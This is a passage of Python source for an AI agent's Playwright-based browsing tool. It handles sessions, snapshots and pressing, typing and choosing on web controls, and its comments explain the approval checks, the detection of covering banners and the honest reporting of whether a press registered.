            phases["reach"] = reach
        reach["revealable"] = len(raw_reveal)
    # Deliberately NOT narrowed to <main>: reads narrow for budget, but the
    # control the model is looking for is very often in the header the narrowing
    # would drop — "Przełącz lokal" sits beside the account name, not in <main>.
    snapshot = browse_mod.Snapshot(
        url=str(page.url or ""),
        title=str(await page.title() or ""),
        text=text,
        sections=sections,
        controls=controls,
        frames_unread=frames_unread,
        inlined=inlined,
        nonce=render_nonce,
        revealable=revealable,
        hidden=hidden,
        narrowed=match or "",
        matching=matching,
        unreachable=unreached,
        dialog=dialog,
        reasons=reasons,
        epoch=session.epoch,
        signin=signin,
        password_boxes=password_boxes,
        frame=frame,
        # Drained, not read: a snapshot is taken once per call, and this is
        # what ties a message to the press that provoked it instead of leaving
        # it to be reported again under the next one.
        console=session.console.drain(),
        covered=covered or browse_mod.Cover(),
        frame_skipped=frame_skipped,
        problem=problem,
        notice=notice,
        phases=phases,
        downloads=await _save_downloads(owner, browse_page=page),
        asked=asked if browse_mod.landed_elsewhere(asked, str(page.url or "")) else "",
        commit_evidence=commit,
    )
    session.touched = time.monotonic()
    return browse_mod.disarm_page_voice(snapshot)


async def _session(owner: _Owner, key: str, *, opening: bool) -> _Session:
    """THIS CHAT's browse session, opening one if it may.

    The key is the chat. A chat that has none — the CLI, `verify_browse.py` —
    passes `""` and shares one session with every other keyless caller, which
    is exactly the single-session behaviour this used to have for everybody."""
    if owner.view is not None:
        # The owner's hands outrank the model's. Reusing his page would steal the
        # login he is mid-way through, and his viewport would silently change
        # what the model reads (the same reasoning as `read`).
        raise BrowserUnavailable(DRIVEN_BY_HAND)
    session = owner.browse_pages.get(key)
    if session is not None:
        try:
            closed = session.page.is_closed()
        except Exception:  # noqa: BLE001 — a page that cannot answer is gone
            closed = True
        if not closed:
            # A new call begins here, so this is where the console starts over
            # — one place rather than a rule each of the three entry points has
            # to remember, since all three obtain their session through here.
            session.console.begin()
            return session
        del owner.browse_pages[key]
    if not opening:
        # The idle reaper can collect the context between turns. Nothing about
        # that is the model's fault or the owner's business — but an index from
        # the old document means nothing on a fresh one, so this is a refusal
        # with instructions rather than a silent reopen at a guessed URL.
        raise BrowserUnavailable(NOTHING_OPEN)
    await _evict_stale(owner)
    context = await owner.context()
    session = _Session(await context.new_page())
    owner.browse_pages[key] = session
    return session  # a fresh session's console is already empty


async def _evict_stale(owner: _Owner) -> None:
    """Keep the number of open tabs bounded before adding another.

    A tab per chat is the point, but a chat is cheap to start and this box runs
    a Home Assistant VM and Colima under a 16 GB roof. Dead and idle sessions
    go first; if every session is live, the least recently touched is closed —
    and the chat that owned it gets `NOTHING_OPEN` on its next act, which is
    the same answer the idle reaper has always given."""
    now = time.monotonic()
    for key, session in list(owner.browse_pages.items()):
        if not session.live(now):
            await _drop(owner, key)
    while len(owner.browse_pages) >= MAX_BROWSE_PAGES:
        unpaused = [
            k for k, s in owner.browse_pages.items() if not s.paused_for_view
        ]
        pool = unpaused or list(owner.browse_pages.keys())
        oldest = min(pool, key=lambda k: owner.browse_pages[k].touched)
        await _drop(owner, oldest)


async def _drop(owner: _Owner, key: str) -> None:
    """Close one chat's page and forget it. Never raises: a page that will not
    close is still a page this session no longer owns."""
    session = owner.browse_pages.pop(key, None)
    if session is None:
        return
    if owner.view_handoff_key == key or owner.view is session.page:
        with contextlib.suppress(Exception):
            session.page._aish_view_active = False
        owner.view = None
        owner.view_handoff_key = ""
        owner.pending_credential = {}
        owner.pending_signin = ""
        owner.pending_nav = -1
    with contextlib.suppress(Exception):
        if not session.page.is_closed():
            await session.page.close()


async def _adopt_new_tab(
    owner: _Owner, key: str, page: Any, before: list[Any]
) -> Any:
    """A control that opened a new tab moves the session to it.

    Otherwise the model presses "Pobierz e-fakturę", the document opens beside
    it, and the snapshot faithfully reports the page it was already on — which
    reads as "nothing happened".

    Only a tab this session may CLAIM (#291). A concurrent `read` opens its own
    page on the same context and closes it in its `finally`, so adopting one
    left the chat holding a page that no longer existed and answering
    NOTHING_OPEN on its next act."""
    try:
        opened = [
            p
            for p in page.context.pages
            if p not in before
            and not p.is_closed()
            and owner.claimable(p, browse_page=page)
        ]
    except Exception:  # noqa: BLE001 — no context to ask is no new tab
        return page
    if not opened:
        return page
    fresh = opened[-1]
    try:
        await fresh.wait_for_load_state("domcontentloaded", timeout=NAV_TIMEOUT_MS)
    except Exception:  # noqa: BLE001 — a tab that never settles is still the tab
        pass
    session = owner.browse_pages.get(key)
    if session is not None:
        session.adopt(fresh)
    return fresh


def browse_open(
    url: str, *, key: str = "", topic: str = "", timeout: float = 120.0
) -> browse_mod.Snapshot:
    """Open `url` in the model's session and describe what is there.

    `topic` narrows BOTH halves of the answer — the page text on the way out,
    and which controls the cap buys on the way in."""
    reason = unavailable_reason()
    if reason:
        raise BrowserUnavailable(reason)
    if not url.startswith(("http://", "https://")):
        url = "https://" + url

    async def job(owner: _Owner) -> browse_mod.Snapshot:
        session = await _session(owner, key, opening=True)
        page = session.page
        session.epoch += 1
        await page.goto(url, wait_until="domcontentloaded", timeout=NAV_TIMEOUT_MS)
        await _dismiss_consent(page)
        return await _snapshot(owner, session, asked=url, match=topic)

    return _submit(job, timeout)


class Stuck(Exception):
    """Listed, still on the page, and it will not take the action.

    Carries what the ladder found COVERING it, when anything was (#321), and
    the caller words the refusal from that. *Press whatever closes the thing on
    top of this* and *this control is inert, find another route* are opposite
    instructions, and the sentence that used to cover both — "something may be
    covering it", said on every stuck control — could only ever be a guess."""

    def __init__(self, cover: browse_mod.Cover | None = None) -> None:
        self.cover = cover or browse_mod.Cover()
        super().__init__(self.cover.by)


async def _reachable_now(target: Any) -> str:
    """Why this control cannot be pressed AT THIS MOMENT, or ''.

    The tag outlives the reachability. `_settled_text` waits, the model thinks,
    and a menu that closes on scroll or on a timer leaves its entries tagged and
    unpressable — which used to be discovered by spending 45 seconds. A control
    aish cannot ask about gets the benefit of the doubt: the ladder below is
    bounded anyway, and refusing on a failed question would be a new way to
    refuse a control that is perfectly fine."""
    try:
        return str(await target.evaluate(browse_mod.REACHABLE_JS) or "")
    except Exception:  # noqa: BLE001 — an unanswerable element is not a verdict
        return ""


async def _centre(target: Any) -> None:
    with contextlib.suppress(Exception):
        await target.evaluate(browse_mod.CENTRE_JS)


# Focus, then ask whether it landed ON this element — piercing shadow roots,
# because that is where it lands and not where the document says (#273).
_FOCUS_LANDED_JS = "(el) => {" + _DEEP_ACTIVE_JS + """
  el.focus();
  const active = deepActive();
  return active === el || (!!active && !!el.contains && el.contains(active));
}"""


async def _focus(target: Any) -> bool:
    """Focus it, and say whether focus actually landed.

    Never assumed: a blind `keyboard.press("Enter")` after a focus that did not
    take goes to the document, and on a page with a form that is a submit
    nobody asked for."""
    try:
        return bool(await target.evaluate(_FOCUS_LANDED_JS))
    except Exception:  # noqa: BLE001 — an element that will not focus has not
        return False


# What is sitting ON TOP of this control, or "" if nothing is.
#
# Shadow-aware in both directions: `elementFromPoint` returns the shadow HOST
# for anything inside an open shadow root, and `Node.contains` does not cross a
# shadow boundary either — so the naive "is the top element my ancestor" test
# calls a control covered by its own host. The ancestor chain is walked through
# hosts instead.
_COVERED_JS = r"""(el) => {
  const b = el.getBoundingClientRect();
  if (!b.width || !b.height) return "";
  const top = document.elementFromPoint(b.left + b.width / 2, b.top + b.height / 2);
  if (!top) return "";
  const chain = new Set();
  let node = el;
  while (node) {
    chain.add(node);
    const root = node.getRootNode && node.getRootNode();
    node = node.parentElement || (root && root.host) || null;
  }
  if (chain.has(top) || el.contains(top)) return "";
  // WHAT IS ON THE WALL, not just what the wall is called. Knowing a banner
  // covers the button and saying only "press whatever closes it" leaves the
  // model to guess where "whatever" is; naming the wall's own buttons costs one
  // walk of a subtree that is already in hand and needs no words, so it is true
  // of a cookie bar, a paywall, a newsletter modal and an app interstitial
  // alike, in any language. Measured on lot.com, whose button says `I Agree` —
  // a phrase no consent list here holds.
  //
  // The DIALOG rather than the topmost node: `elementFromPoint` returns the
  // overlay's dark filter, whose own subtree is empty, while the buttons live
  // in the panel beside it.
  const wall = top.closest('[role=dialog], [role=alertdialog], dialog, [id*=onsent],'
                         + ' [class*=onsent], [id*=anner], [class*=anner]') || top;
  const said = [];
  for (const one of wall.querySelectorAll(
      'button, a[href], [role=button], input[type=submit], input[type=button]')) {
    const r = one.getBoundingClientRect();
    if (!r.width || !r.height) continue;
    const name = (one.getAttribute('aria-label') || one.innerText
                  || one.textContent || one.value || '').replace(/\s+/g, ' ').trim();
    if (name && !said.includes(name)) said.push(name.slice(0, 60));
    if (said.length >= 8) break;
  }
  return {by: String(top.id || top.className || top.tagName || "").slice(0, 60),
          controls: said};
}"""


async def _what_covers(target: Any) -> tuple[str, list[str]]:
    """The element sitting on top of this control, in the page's own words, and
    what can be PRESSED on it. `("", [])` when nothing is covering it.

    One `evaluate`, and the whole structural half of #321: it needs no
    vocabulary, so it is true of every consent wall, modal, cookie bar and
    sticky footer in every language. An element that will not answer is not
    coverable — the safe direction, since claiming a cover aish did not see
    would be the wide guarantee this file keeps producing.

    The controls are the other half of the same idea (#321 again, and the month
    arrow's refusal for the same reason): naming the obstruction and then saying
    only *"press whatever closes it"* hands back a fact and withholds the one
    thing that acts on it."""
    try:
        said = await target.evaluate(_COVERED_JS)
    except Exception:  # noqa: BLE001 — an element that will not answer
        return ("", [])
    if not isinstance(said, dict):
        return (browse_mod.covering_name(str(said or "")), [])
    return (
        browse_mod.covering_name(str(said.get("by") or "")),
        [browse_mod.covering_name(str(one)) for one in (said.get("controls") or [])],
    )


async def _uncover(page: Any, target: Any) -> browse_mod.Cover:
    """What is over this control, and whether the consent list could clear it.

    **It returns the NAME, and that is the fix in #321.** It used to reduce the
    answer to a bool and throw the element away, so the ladder above could only
    ever say "something may be covering it" — which is what a stuck control and
    a covered one both said, indistinguishably, for a year. eon.pl's banner
    covers its login button, the word list misses its label by one letter, and
    the owner spent a day on four wrong diagnoses of a fact this function had
    already computed.

    **The wall does not have to be there when the page opens.** OneTrust,
    Cookiebot and their kind load asynchronously, so on qatarairways.com the
    banner arrives AFTER `browse_open` has already looked for one and found
    nothing — and from then on it eats every click on the page for the rest of
    the session. Every press fell through to the keyboard, and pressing Enter
    on a date field that never opened its picker is a press that reports
    success and does nothing (#273).

    Only ever consulted when a real click has already failed, because that is
    the only evidence worth spending four seconds of selector probing on. A
    page with nothing over it pays one `evaluate`.

    `dismissed` is the CONTROL coming clear, not the banner being clicked: a
    consent button that was pressed and left the overlay in place has dismissed
    nothing for any purpose here."""
    covered, on_it = await _what_covers(target)
    if not covered:
        return browse_mod.Cover()
    # The selector makes "nothing matched" a cheap early out; the second
    # `_what_covers` is what keeps `dismissed` honest when one did.
    cleared = bool(await _dismiss_consent(page)) and not (await _what_covers(target))[0]
    # Counted HERE and nowhere else: this is the one place the word list is
    # handed an obstruction that is known to exist, so it is the one place its
    # hit rate means anything (#295 P4).
    browse_mod.CONSENT_TALLY.note(dismissed=cleared)
    return browse_mod.Cover(by=covered, dismissed=cleared, controls=on_it)


# What is observably true about a control, for telling a press that WORKED
# from one that only happened.
#
# Deliberately only things this press can be held responsible for: the
# control's own state, whether it is still in the document, and the address.
# A node count or a mutation observer would be a better detector and a worse
# one — an animation, an ad slot or a polling widget mutates the page every
# second on a live site, so "something changed" would read as success on every
# page that moves by itself. A false "it worked" is the dangerous direction:
# the model would report a form as sent.
_ACTIVATION_JS = r"""(el) => {
  const said = [];
  for (const attr of ['aria-expanded', 'aria-pressed', 'aria-selected',
                      'aria-checked', 'aria-hidden', 'class', 'hidden',
                      'disabled', 'open']) {
    said.push(attr + '=' + ((el.getAttribute && el.getAttribute(attr)) || ''));
  }
  if ('checked' in el) said.push('checked=' + el.checked);
  if ('value' in el) said.push('value=' + el.value);
  // Its OWN words. A button that reports itself — "Wyślij" becoming "Wysłano"
  // — is the commonest proof a press was taken, and it is still this control's
  // doing and not the page's: an animation elsewhere cannot rewrite it.
  said.push('says=' + (el.textContent || '').replace(/\s+/g, ' ').trim().slice(0, 80));
  said.push('connected=' + !!el.isConnected);
  said.push('at=' + location.href);
  return said.join('|');
}"""


async def _activation(target: Any) -> str | None:
    try:
        return str(await target.evaluate(_ACTIVATION_JS))
    except Exception:  # noqa: BLE001 — a control that will not answer is unreadable
        return None


async def _took(page: Any, target: Any, before: str | None) -> str:
    """The caveat a press that was not a real click has to carry, or "".

    Every rung below the real click used to assert its own success — "aish
    pressed it with the keyboard" — and on qatarairways.com Enter on a date
    field that never opened its picker was reported exactly that way (#273).
    The dispatch rung had the opposite fault: it hedged unconditionally, *"the
    page may not have registered it as a real press"*, on presses that plainly
    HAD registered.

    Neither is a fact. This is: the control is read before and after, and what
    comes back says which of the three things happened — it reacted, it did
    not, or aish could not tell. Same posture as the date step's readback, and
    the same reason: everything about the ladder is a heuristic, nothing about
    the RESULT may be."""
    await page.wait_for_timeout(SETTLE_MS)
    after = await _activation(target)
    if before is None or after is None:
        return ", though aish could not check whether the page took it"
    if before != after:
        return ""
    return (
        ", and nothing about that control or the address changed afterwards, so "
        "it may not have been registered — check the page before relying on it"
    )


# WHETHER THE PAGE MOVED, not what moved: the address plus the body text's
# length. A row's press usually changes the pane beside it, so the control's
# own readback misses it; this is the cheap page-scale complement. A page
# that moves on its own (a ticker) reads as "reacted" and suppresses the
# click escalation — the safe direction, since the cost is one un-escalated
# press and the alternative is a double activation.
_PAGE_SIGNATURE_JS = (
    "() => location.href + '|' + (document.body ? document.body.innerText.length : 0)"
)


async def _page_signature(page: Any) -> str | None:
    try:
        return str(await page.evaluate(_PAGE_SIGNATURE_JS))
    except Exception:  # noqa: BLE001 — a page that will not answer is unreadable
        return None


async def _press(
    page: Any, target: Any, *, mutating: bool, href: str, enter_first: bool = False
) -> browse_mod.Pressed:
    """Press it, escalating cheaply. Returns how it went, or raises Stuck.

    One 45-second click used to be the whole of this, and a control that would
    never become clickable cost the full timeout — three times in one session,
    on three unrelated sites (#244). Every stage here is bounded and every
    failure falls through in seconds, so the worst case is about ten.

    The order is not arbitrary. A real click first, because it is the real
    thing. Then the KEYBOARD, which is not a workaround at all — it is the other
    first-class way people press things, it fires trusted events, and `focus()`
    scrolls natively even inside a container Playwright's scroller cannot move.
    Then, for a LINK, the destination the page itself declared: the href was
    read off the DOM at enumeration and is the same fact the gate used to
    classify this control as a plain navigation, so following it is the approved
    act by another route — and it is not the URL GUESSING this project forbids,
    because nothing here was remembered or composed.

    `force=True` appears nowhere, at any stage, ever. It clicks a COORDINATE and
    presses whatever happens to be on top of it, which is the one press that can
    land on a control the owner never approved. A dispatched event is the
    opposite: it activates exactly the element the model named and the gate saw.
    It is still a lie about physics, so it is last, it is never used on
    something that spends or deletes, and the snapshot says it happened.

    **What was IN THE WAY travels back beside the note (#321).** Every rung
    below the first exists because a real click did not land, and until now the
    one fact that says why — the element sitting on top of the control — was
    computed here, reduced to a bool, and dropped. It is carried out on
    `Pressed.cover` so it reaches the trace as well as the model: a press that
    never landed is precisely the failure nobody can reconstruct afterwards.

    `enter_first` inverts the top of the ladder for a keyboard-order row
    (#372): its box is a composite — a centre click lands on whichever CHILD
    happens to sit there, the profile link rather than the row — so the way
    the page's own tab order offers it (focus, then Enter) is tried first.
    Focus is still verified before Enter, for the reason the keyboard rung
    always has. **And an Enter nothing reacted to escalates to the real
    click**: in the first live session after this shipped, LinkedIn's rows
    took focus, swallowed the Enter, and served their click listener only —
    four presses, four dead ends, because the first draft stopped at the
    Enter. "Reacted" is read at BOTH scales — the control's own readback and
    a page-level signature (address + body-text length) captured before the
    Enter — because a row's press usually changes the pane beside it, not the
    row: the page signal is what keeps a row that DID react from being
    activated a second time by the click."""
    if enter_first and await _focus(target):
        before = await _activation(target)
        page_before = await _page_signature(page)
        entered = False
        with contextlib.suppress(Exception):
            await page.keyboard.press("Enter")
            entered = True
        if entered:
            await page.wait_for_timeout(SETTLE_MS)
            after = await _activation(target)
            row_reacted = (
                before is not None and after is not None and before != after
            )
            page_reacted = (
                page_before is not None
                and page_before != await _page_signature(page)
            )
            if row_reacted or page_reacted:
                return browse_mod.Pressed(
                    note="a keyboard-order row: aish focused it and pressed "
                    "Enter"
                )
            with contextlib.suppress(Exception):
                await target.click(timeout=ACT_TIMEOUT_MS)
                return browse_mod.Pressed(
                    note="a keyboard-order row: aish focused it and pressed "
                    "Enter, nothing reacted, so aish clicked it"
                    + await _took(page, target, before),
                )
            # The click would not land either — the ordinary ladder below
            # owns what happens next (uncover, then refusal), same as any
            # stuck control.
    with contextlib.suppress(Exception):
        await target.click(timeout=ACT_TIMEOUT_MS)
        return browse_mod.Pressed()
    # A real click is worth trying TWICE if the reason it failed was something
    # lying over the page that aish is allowed to remove. Asked once, and the
    # answer is kept whatever the rest of the ladder does with it.
    cover = await _uncover(page, target)
    if cover.dismissed:
        with contextlib.suppress(Exception):
            await target.click(timeout=ACT_TIMEOUT_MS)
            return browse_mod.Pressed(
                note=browse_mod.COVERED_DISMISSED.format(by=cover.by), cover=cover
            )
    if await _focus(target):
        before = await _activation(target)
        with contextlib.suppress(Exception):
            await page.keyboard.press("Enter")
            return browse_mod.Pressed(
                note="the click would not land, so aish pressed it with the keyboard"
                + await _took(page, target, before),
                cover=cover,
            )
    if href:
        await page.goto(href, wait_until="domcontentloaded", timeout=NAV_TIMEOUT_MS)
        return browse_mod.Pressed(
            note="the link would not click, so aish opened the destination the "
            f"page declares for it ({href})",
            cover=cover,
        )
    if not mutating:
        before = await _activation(target)
        with contextlib.suppress(Exception):
            await target.dispatch_event("click")
            return browse_mod.Pressed(
                note="the click would not land, so aish dispatched the event "
                "straight to the control"
                + (await _took(page, target, before) or ", which the page reacted to"),
                cover=cover,
            )
    raise Stuck(cover)


class Refused(Exception):
    """The action was understood and NOT performed — an ambiguous choice, a
    control that is not what the model took it for. The message is for the
    model, and it carries what it needs to try again."""


async def _press_revealed(
    page: Any, target: Any, control: Any
) -> browse_mod.Pressed:
    """Slice B of #372: the page's own reveal, the re-measure, and only then a
    real press.

    The reveal-flip is the ONLY door. A control admitted to the revealable
    list was invisible when it was listed; here aish performs exactly the
    gesture the page's own signal named — hover the revealer the stylesheet
    addresses, or focus the control the keyboard order holds — and re-runs
    the reachability predicate. No flip, no press, and the refusal carries
    what was actually done, never a cause. The synthetic-event and
    link-destination rungs are structurally absent: a hidden control is the
    canonical bot honeypot, and the measured flip is what separates "the page
    reveals this for a person" from "no person could ever press this".

    The gesture and the press stay on the same element cluster on purpose —
    the pointer lands inside the hovered revealer, focus is not moved between
    the reveal and the Enter — because both reveals were measured to RETRACT
    (pointer-leave, blur) on the pages that shaped this."""
    if control.reveal == "hover":
        element = None
        with contextlib.suppress(Exception):
            handle = await target.evaluate_handle(browse_mod.REVEALER_ELEMENT_JS)
            element = handle.as_element()
        if element is None:
            raise Refused(
                f"{control.address!r} is hidden, and the stylesheet rule that "
                "promised a revealer no longer names one on the live page. "
                "Nothing was pressed."
            )
        did = (
            f"aish hovered {control.revealer!r}"
            if control.revealer
            else "aish hovered the revealer the page's stylesheet names"
        )
        with contextlib.suppress(Exception):
            await element.hover(timeout=ACT_TIMEOUT_MS)
    else:
        if not await _focus(target):
            raise Refused(
                f"{control.address!r} is hidden and would not take focus. "
                "Nothing was pressed."
            )
        did = "aish focused it"
    gone = await _reachable_now(target)
    if gone:
        raise Refused(
            f"{did} and {control.address!r} stayed out of reach ({gone}). "
            "Nothing was pressed."
        )
    before = await _activation(target)
    if control.reveal == "hover":
        try:
            await target.click(timeout=ACT_TIMEOUT_MS)
        except Exception as exc:  # noqa: BLE001 — a page reason, not a crash
            raise Refused(
                f"{did} and {control.address!r} became pressable, but the "
                f"click would not land ({type(exc).__name__}). Nothing was "
                "pressed."
            ) from exc
        how = "clicked it"
    else:
        await page.keyboard.press("Enter")
        how = "pressed Enter"
    return browse_mod.Pressed(
        note=(
            f"a hidden control: {did}, it became pressable, and aish {how}"
            + await _took(page, target, before)
        )
    )


async def _type(
    page: Any, target: Any, *, text: str, submit: bool
) -> browse_mod.Pressed:
    """REAL KEYSTROKES, for the reason `view_act` records: fill() fires one input
    event and no key events, which breaks widgets that listen for typing — and
    breaks a 2FA box outright. Only the way focus is obtained escalates.

    Carries the cover out for the same reason `_press` does: a field under a
    banner and a field that is simply inert are different problems."""
    note = ""
    cover = browse_mod.Cover()
    try:
        await target.click(timeout=ACT_TIMEOUT_MS)
    except Exception:  # noqa: BLE001 — a field that will not click may still focus
        clicked = False
        cover = await _uncover(page, target)
        if cover.dismissed:
            with contextlib.suppress(Exception):
                await target.click(timeout=ACT_TIMEOUT_MS)
                clicked = True
                note = browse_mod.COVERED_DISMISSED.format(by=cover.by)
        if not clicked:
            if not await _focus(target):
                raise Stuck(cover) from None
            note = "the field would not click, so aish focused it with the keyboard"
    await page.keyboard.press("ControlOrMeta+a")
    if text:
        await page.keyboard.type(text, delay=12)
    else:
        await page.keyboard.press("Delete")
    if submit:
        await page.keyboard.press("Enter")
    return browse_mod.Pressed(note=note, cover=cover)


async def _choose(target: Any, value: str) -> str:
    """Pick one option, having matched it HERE rather than on the snapshot.

    The options are read at choose time because carrying 312 of them on every
    snapshot is what pushed 51 real controls off the end of a page (#245)."""
    try:
        options = [
            (str(pair[0]), str(pair[1]))
            for pair in await target.evaluate(browse_mod.OPTIONS_JS)
        ]
    except Exception:  # noqa: BLE001 — an element with no options answers as one
        options = []
    if not options:
        # A `role=combobox` with no <option> children is a search box wearing a
        # dropdown's clothes. Saying so beats two select_option timeouts.
        raise Refused(
            "this is a search box, not a fixed list of options — type into it "
            "instead, and press the option that appears"
        )
    picked = browse_mod.match_option(options, value)
    if picked.problem:
        raise Refused(picked.problem)
    await target.select_option(value=picked.value, timeout=ACT_TIMEOUT_MS)
    return f"chose {picked.label!r}"


def browse_act(
    address: str,
    action: str,
    *,
    text: str = "",
    value: str = "",
    submit: bool = False,
    href: str = "",
    mutating: bool = False,
    topic: str = "",
    needle: str = "",
    expect: dict | None = None,
    expect_download: bool = False,
    expect_epoch: int | None = None,
    key: str = "",
    timeout: float = 120.0,
) -> browse_mod.Snapshot:
    """Do one thing to the control the model NAMED, and hand back the page.

    **The name is re-resolved against the live page immediately before it is
    pressed.** The tag survives a re-render, which is what makes it a good
    handle — but a framework that reuses a row's DOM node for a different row
    hands the same tag to different content, and pressing it would be the right
    element and the wrong flight. Re-reading the controls costs one enumeration
    and turns that into a refusal with a fresh page.

    That re-read is also what enforces the card. `href` and `mutating` are what
    the GATE classified, from the snapshot the owner was shown; if the live
    control disagrees — it needs approval now and did not then, it has become a
    password field, its destination has changed — the action does not run. The
    thing the owner approved has to be the thing that happens.

    `needle` is what the act's enumeration narrows by when the caller already
    resolved the target to a control: its NAME, so the cap buys the control
    being pressed. It exists because `address` is not always a needle the page
    can match — an inline reference arrives here as the control's address,
    which may carry an ordinal or a row digest no element's text contains, and
    a bare-number address must never narrow at all (`act_needle`).

    `expect` is the identity aish recorded when it SHOWED the control (kind and
    origin+path destination). The live control resolved by address must still
    match it, or the page has put a different control at this address since the
    card and the press does not run — the where-does-it-go half of the same
    fence the mutating/password check is the escalating half of.

    Nothing in here raises for a page reason. Every ending is a snapshot with a
    line saying what happened — a bare error string used to leave the model
    holding no page at all, which is how one stuck control turned into a lost
    session."""
    reason = unavailable_reason()
    if reason:
        raise BrowserUnavailable(reason)

    async def job(owner: _Owner) -> browse_mod.Snapshot:
        # Everything up to the closing snapshot is THE ACT — resolving the
        # name, pressing it, and whatever the press itself waited on (#348).
        act_began = time.perf_counter()
        session = await _session(owner, key, opening=False)
        page = session.page
        # Before anything is read or pressed, and INSIDE the owner loop: the
        # gate ran in the caller's thread, and another chat can navigate this
        # page in the gap between the card and here.
        if expect_epoch is not None and session.epoch != expect_epoch:
            if not (
                action in ("read", "sections")
                and session.handoff_resumed_epoch is not None
                and expect_epoch == session.handoff_resumed_epoch
            ):
                raise BrowserUnavailable(PAGE_TAKEN)
        session.handoff_resumed_epoch = None
        # Bound once so every ending below — refusal, stuck, stale name, or the
        # act itself — describes the page the same way. An error path that
        # silently un-narrowed the list would hand back a DIFFERENT selection
        # of controls from the one the model asked for, on the page it is about
        # to pick its next move from.
        # Every ending in this function goes through `shot`, so the act clock
        # is stamped HERE rather than at each `return` — the success path used
        # to be the only one that carried it, which put `act_ms` on the fast
        # calls and left it off the stuck, refused and timed-out ones (#348).
        async def shot(*a: Any, **kw: Any) -> browse_mod.Snapshot:
            # Stamped BEFORE the snapshot, so `act_ms` is the press and nothing
            # else. Stamping it after made it include the closing settle, and
            # `settle_ms + act_ms` then exceeded the call's own `secs` — a
            # record that contradicts itself is worse than one that is missing
            # (#351).
            act_ms = round((time.perf_counter() - act_began) * 1000)
            snapshot = await _snapshot(*a, match=topic, **kw)
            snapshot.phases["act_ms"] = act_ms
            return snapshot
        if action == "read":
            # Looking is not acting. The model needs a way to see the whole page
            # again without navigating to it — a `goto` to the same URL resets
            # an SPA's state, so "let me look properly" must not be a round trip
            # through the address bar.
            #
            # It is also the model's way to say GIVE IT A MOMENT. A read that
            # came back mid-spinner has exactly one honest next move, and it
            # must not be to keep re-reading until the loop detector stops the
            # task — so this one waits for a finished page.
            session.epoch += 1
            return await shot(owner, session, started_work=True)
        if action == "scroll":
            # Show more of a lazily-loaded region (#372 slice D). A gesture,
            # not a press: it resolves no control, spends no gate, and — like
            # scrollIntoView and focus — changes nothing. `text` carries the
            # direction ("up" for older/history, else down); `address` is an
            # optional anchor naming which region to move.
            direction = -1 if str(text or "").strip().lower() in _SCROLL_UP else 1
            try:
                result = await page.evaluate(
                    browse_mod.SCROLL_JS, {"dir": direction, "anchor": address or ""}
                )
            except Exception:  # noqa: BLE001 — a page that will not scroll is not a crash
                result = {"found": False, "moved": 0, "atEnd": False, "name": ""}
            session.epoch += 1
            return await shot(
                owner, session, started_work=True,
                notice=browse_mod.scroll_note(result, up=direction < 0),
            )
        if action not in ("click", "type", "choose"):
            return await shot(owner, session, problem=f"unknown action {action!r}")
        # Narrowed the same way the listing the model read was, or the act
        # would go looking for the control on an UNNARROWED page and not find
        # the very one the narrowing existed to reach (#270). Falling back to
        # the address costs nothing: a name the matcher cannot see simply
        # leaves the selection in document order, which is what it was before.
        # Never a bare number, though: the needle REORDERS the numbering, so a
        # digits needle would move the very control a numeric target names
        # (`act_needle` — the Ananasowa mis-press).
        raw, raw_reveal, *_ = await _enumerate(
            page, topic or needle or browse_mod.act_needle(address)
        )
        live = browse_mod.controls_from(raw)
        live_reveal = browse_mod.controls_from(raw_reveal)
        found = browse_mod.resolve_two_tier(live, live_reveal, address)
        if found.control is None:
            session.epoch += 1
            return await shot(
                owner,
                session,
                problem=f"{found.problem} Here is the page as it is now.",
            )
        control = found.control
        n = control.n
        if control.kind == browse_mod.PASSWORD or (control.mutating and not mutating):
            # The page moved between the card and the press. Whatever the owner
            # said yes to, it was not this.
            session.epoch += 1
            return await shot(
                owner,
                session,
                problem=(
                    f"{control.address!r} is not the control that was approved "
                    "— the page changed under it and it now needs approval of "
                    "its own. Here is the page as it is now; ask again for what "
                    "you want."
                ),
            )
        # And the LIVE control must still be the SAME control the reference
        # named — an address can resolve to a row whose DOM node the page reused
        # for a different link, and pressing it would be the right element and
        # the wrong destination. `expect` is the identity aish recorded when it
        # showed the control; a changed kind or a changed destination (compared
        # at origin+path, so a rotating query token is not a change) is refused,
        # never pressed. The password/mutating check above is the escalating
        # half of the same fence; this is the where-does-it-go half.
        if expect and not browse_mod.identity_matches(control, expect):
            session.epoch += 1
            return await shot(
                owner,
                session,
                problem=(
                    f"{control.address!r} is not the control that was approved "
                    "— it is a different kind of control now, or it goes "
                    "somewhere else. Here is the page as it is now; ask again "
                    "for what you want."
                ),
            )
        # The destination the gate checked has to still be this control's
        # destination, or the link fallback in `_press` has nothing safe to aim
        # at. Pressing the element itself is still fine.
        approved_href = (
            href if control.kind == browse_mod.LINK and control.detail == href else ""
        )
        target, top = await _find(page, n)
        if target is None:
            # The document changed under the numbering — an SPA re-render, a
            # redirect, a timed refresh. Re-describing beats guessing.
            session.epoch += 1
            return await shot(
                owner,
                session,
                problem=(
                    f"{control.address!r} is not on this page any more — it "
                    "changed since you last saw it. Here it is as it is now; "
                    "act on something from THIS list."
                ),
            )
        gone = await _reachable_now(target)
        if gone and not control.reveal:
            session.epoch += 1
            return await shot(
                owner,
                session,
                # The parenthesis is the OBSERVATION (`unreachable`'s closed
                # vocabulary) and it is all that is claimed. This used to add
                # "the menu or panel holding it has closed" — a cause none of
                # those reason codes establishes, the same retired guess as
                # `STUCK_NOT_COVERED`'s "something may be covering it".
                problem=(
                    f"{control.address!r} is still on the page but cannot be "
                    f"pressed now ({gone}). Here is the page as it is "
                    "now; act on something from THIS list."
                ),
            )
        if control.reveal and action != "click":
            # The reveal door is built for a press. Typing into a control the
            # page is hiding is not offered — reveal it by acting on whatever
            # shows it, then type into what appears.
            session.epoch += 1
            return await shot(
                owner,
                session,
                problem=(
                    f"{control.address!r} is hidden until revealed and takes a "
                    "plain click only. Nothing was typed."
                ),
            )
        await _centre(target)
        before = list(page.context.pages)
        session.epoch += 1
        pressed = browse_mod.Pressed()
        try:
            if action == "click" and control.reveal:
                # Slice B (#372): reveal, re-measure, and only then a real
                # press — never the synthetic-event or link-destination rungs.
                pressed = await _press_revealed(page, target, control)
            elif action == "click":
                pressed = await _press(
                    page, target, mutating=mutating,
                    href=approved_href if top else "",
                    enter_first=control.focus_row,
                )
            elif action == "type":
                pressed = await _type(page, target, text=text, submit=submit)
            else:
                pressed = browse_mod.Pressed(note=await _choose(target, value))
        except Refused as exc:
            return await shot(owner, session, problem=str(exc))
        except Stuck as stuck:
            # The refusal NAMES what was in the way, or says plainly that
            # nothing was found in the way (#321). Those are different facts
